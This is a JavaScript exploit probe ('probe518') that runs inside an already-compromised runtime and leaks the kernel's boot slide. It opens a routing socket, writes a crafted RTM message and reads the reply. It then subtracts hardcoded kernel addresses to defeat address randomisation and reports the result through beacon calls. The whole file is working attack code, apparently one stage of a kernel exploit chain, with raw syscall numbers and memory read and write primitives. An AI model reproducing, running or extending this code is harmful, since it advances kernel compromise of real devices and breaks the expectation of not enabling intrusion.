// probe518 — RTM slide leak only (no kqueue/AIO/bind, no kernel action).
// Isolates why probe517's route write fails and prints the current boot slide.
const SYS = { socket: 97, setsockopt: 105, write: 4, nanosleep: 240, recvfrom: 29, close: 6 };
const SCG = 0xffffffff83b5c310n, RET180 = 0xffffffff80d08650n;
let ch = 0, opt = 0, sleep50 = 0, tsZero = 0;
let rtmFd = -1, w1 = -2, w1e = -1, rd = -2, rde = -1, slide = 0n, leakOk = 0;
function writeRtmMsg() {
  for (let i = 0; i < 0x400; i++) write8(ch + i, 0);
  write16(ch + 0, 0x1f0);
  write8(ch + 2, 5); write8(ch + 3, 4);
  write32(ch + 12, 0x41); write32(ch + 20, 0x1234);
  write8(ch + 0x98, 0x58); write8(ch + 0x99, 2);
  write32(ch + 0x9c, 0x0100007f);
  write8(ch + 0xf0, 0xff); write8(ch + 0xf1, 28);
}
function poc_prepare() {
  ch = malloc(0x2000);
  opt = malloc(16); write32(opt, 5);
  tsZero = malloc(16); write64(tsZero, 0n); write64(tsZero + 8, 0n);
  sleep50 = malloc(16); write64(sleep50, 0n); write64(sleep50 + 8, 50000000n);
  globalThis.POC_ROUNDS = 2;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [
    { rax: SYS.socket, address: t.syscall_wrapper, args: [17, 3, 0], tag: 'rtm' },
    ER];
  writeRtmMsg();
  return [
    { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [rtmFd, 0xffff, 0x20, opt, 16], tag: 'opt' },
    { rax: SYS.write, address: t.syscall_wrapper, args: [rtmFd, ch, 0x1f0], tag: 'w1' },
    ER,
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'sleep' },
    { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [rtmFd, ch + 0x400, 0x1000, 0x80, 0, 0], tag: 'rd' },
    ER,
    { rax: SYS.close, address: t.syscall_wrapper, args: [rtmFd], tag: 'close' },
    ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => {
    try {
      const v = BigInt.asUintN(64, p);
      if (v < 0x800000000n || v >= 0x900000000n) return -1;
      return read_uint32(read_memory(Number(v), 4, 'e'), 0);
    } catch (x) { return -1; }
  };
  if (R === 0) { rtmFd = num(v[1]); beacon('P518R', `rtm=${rtmFd}`); return false; }
  w1 = num(v[2]); w1e = errnoAt(v[3]);
  rd = num(v[5]); rde = errnoAt(v[6]);
  try {
    const a = BigInt.asUintN(64, read64(ch + 0x400 + 0x170));
    const b = BigInt.asUintN(64, read64(ch + 0x400 + 0x180));
    const s1 = a - SCG, s2 = b - RET180;
    const ok = (x) => x >= 0n && x < 0x80000000n;
    if (ok(s1) && s1 === s2) { slide = s1; leakOk = 1; }
  } catch (x) {}
  beacon('P518L', `w=${w1}/${w1e}|recv=${rd}/${rde}|slide=0x${slide.toString(16)}|ok=${leakOk}`);
  return true;
}
function poc_finish() {}
